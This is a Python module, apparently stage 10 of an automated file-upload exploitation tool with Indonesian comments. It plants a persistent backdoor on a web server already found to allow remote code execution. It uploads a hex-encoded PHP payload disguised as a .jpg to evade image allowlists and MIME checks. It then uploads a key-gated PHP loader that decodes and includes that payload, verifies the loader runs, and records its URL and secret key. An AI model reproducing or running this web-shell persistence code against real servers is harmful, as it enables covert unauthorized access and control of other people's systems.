# stages/s10_persist.py
import random
import string
import hashlib
import re
from core.stage import BaseStage
from core.context import ScanContext
from core.http import record_status, polite_delay
from stages.s6_control import locate_stored_file, snapshot_files, listing_pages

LOADER_TEMPLATE = (
    "<?php $k=$_GET['k']??''; if(!hash_equals('{key}',$k)) exit;\n"
    "$e=__DIR__.'/{engine_file}';\n"
    "if(!is_readable($e)) exit;\n"
    "$t=sys_get_temp_dir().'/'.md5_file($e).'.inc';\n"
    "if(!is_file($t)) file_put_contents($t, hex2bin(preg_replace('/\\s+/','',file_get_contents($e))));\n"
    "include $t;\n"
)

ENGINE_BODY = b'<?php echo "PERSIST-" . php_uname("s") . "-" . get_current_user(); ?>'


class S10Persist(BaseStage):
    @property
    def name(self) -> str:
        return "Tahap 10 - Persist (loader + engine)"

    def can_run(self, ctx: ScanContext) -> bool:
        if not getattr(ctx, "persist_mode", False):
            return False
        if ctx.verdict not in ("RCE", "RCE_THEN_DELETED"):
            return False
        if not ctx.active_form:
            return False
        return not ctx.aborted

    def run(self, ctx: ScanContext) -> None:
        print(f"  [{self.name}] Mode --persist aktif. Upload loader + engine...")

        form = ctx.active_form
        action_url = form["action_url"]
        field_name = form["file_fields"][0]
        data_fields = form.get("data_fields", {})
        ajax_headers = {"X-Requested-With": "XMLHttpRequest"}

        token = "".join(random.choices(string.ascii_lowercase + string.digits, k=8))
        # P6-4: ekstensi engine pakai .jpg supaya lolos allowlist gambar
        engine_name = f"eng_{token}.jpg"
        loader_name = f"ldr_{token}.php"
        key = "".join(random.choices(string.ascii_letters + string.digits, k=24))

        engine_mime = "image/jpeg" if ctx.gates.get("G-MIME") else "application/octet-stream"

        engine_hex = ENGINE_BODY.hex().encode("ascii")
        files_eng = {field_name: (engine_name, engine_hex, engine_mime)}
        pages = listing_pages(ctx, form)                     # P7-8: baseline
        before = snapshot_files(ctx, pages)
        try:
            polite_delay(0.3, 0.8)
            res_e = ctx.client.post(action_url, files=files_eng, data=data_fields, headers=ajax_headers)
            record_status(ctx, res_e.status_code)
            print(f"      -> Engine {engine_name} dikirim (status {res_e.status_code}, mime {engine_mime})")
        except Exception as e:
            print(f"      [!] Error upload engine: {e}")
            return

        base = str(ctx.target.base_url).rstrip("/")
        # P7-8: engine dicari lewat helper s6 (response + listing diff + autoindex
        # + blind probe). Tanpa listing diff, target yang me-rename file (uniqid)
        # SELALU gagal di sini - persis kelas target yang jadi alasan #6 dibuat.
        engine_url, engine_stored = locate_stored_file(
            ctx, res_e, engine_name, engine_hex,
            action_url=action_url, strict=False,
            before_snapshot=before, pages=pages,
        )
        if engine_url:
            engine_name = engine_stored or engine_name
            # P7-8: keberadaan saja tidak cukup - isi WAJIB identik, kalau tidak
            # handler re-encode (GD) menghasilkan engine yang tak bisa di-hex2bin.
            try:
                _chk = ctx.client.get(engine_url)
                if _chk.content != engine_hex:
                    print(f"      [!] Engine tidak tersimpan apa adanya "
                          f"(md5 {hashlib.md5(_chk.content).hexdigest()} != "
                          f"{hashlib.md5(engine_hex).hexdigest()}) -> batalkan persist")
                    ctx.evidence.append(f"Persist dibatalkan: engine re-encode {engine_url}")
                    return
            except Exception as e:
                print(f"      [!] Gagal verifikasi isi engine: {e}")
                return

        if not engine_url:
            print("      [!] Engine tidak tertulis -> batalkan persist")
            ctx.evidence.append("Persist dibatalkan: engine tidak tersimpan")
            return

        engine_dir = engine_url.rsplit("/", 1)[0] + "/"

        loader_body = LOADER_TEMPLATE.format(key=key, engine_file=engine_name).encode("utf-8")
        files_ldr = {field_name: (loader_name, loader_body, "image/jpeg")}
        before_ldr = snapshot_files(ctx, pages)               # P7-8: baseline
        try:
            polite_delay(0.3, 0.8)
            res_l = ctx.client.post(action_url, files=files_ldr, data=data_fields, headers=ajax_headers)
            record_status(ctx, res_l.status_code)
            print(f"      -> Loader {loader_name} dikirim (status {res_l.status_code})")
        except Exception as e:
            print(f"      [!] Error upload loader: {e}")
            return

        # loader dieksekusi server -> isinya berubah, jadi strict=False
        loader_url, loader_stored = locate_stored_file(
            ctx, res_l, loader_name, loader_body,
            action_url=action_url, strict=False,
            before_snapshot=before_ldr, pages=pages,
        )
        if loader_url:
            loader_name = loader_stored or loader_name

        if not loader_url:
            print("      [!] Gagal menemukan URL loader")
            return

        try:
            v_no = ctx.client.get(loader_url)
            if v_no.status_code == 200 and len(v_no.content) == 0:
                print("      [v] Loader tanpa key -> 0 byte (OK)")
            else:
                print(f"      [!] Loader tanpa key balas {len(v_no.content)} byte")

            v_ok = ctx.client.get(loader_url + "?k=" + key)
            if v_ok.status_code == 200 and "PERSIST-" in v_ok.text:
                print(f"      [v] LOADER AKTIF! Output: {v_ok.text.strip()[:200]}")
                ctx.evidence.append(f"PERSIST loader: {loader_url}?k={key}")
                ctx.evidence.append(f"ENGINE (hex-as-text): {engine_url}")
                ctx.phpinfo["persist"] = {
                    "loader_url": loader_url,
                    "loader_key": key,
                    "engine_url": engine_url,
                    "loader_md5": hashlib.md5(loader_body).hexdigest(),
                    "engine_md5": hashlib.md5(engine_hex).hexdigest(),
                    "cleanup": f"rm {loader_url.rsplit('/', 1)[-1]} {engine_url.rsplit('/', 1)[-1]}",
                }
            else:
                print(f"      [!] Loader tidak mengeksekusi engine (status {v_ok.status_code})")
                print(f"         Body: {v_ok.text[:200]}")
        except Exception as e:
            print(f"      [!] Error verifikasi loader: {e}")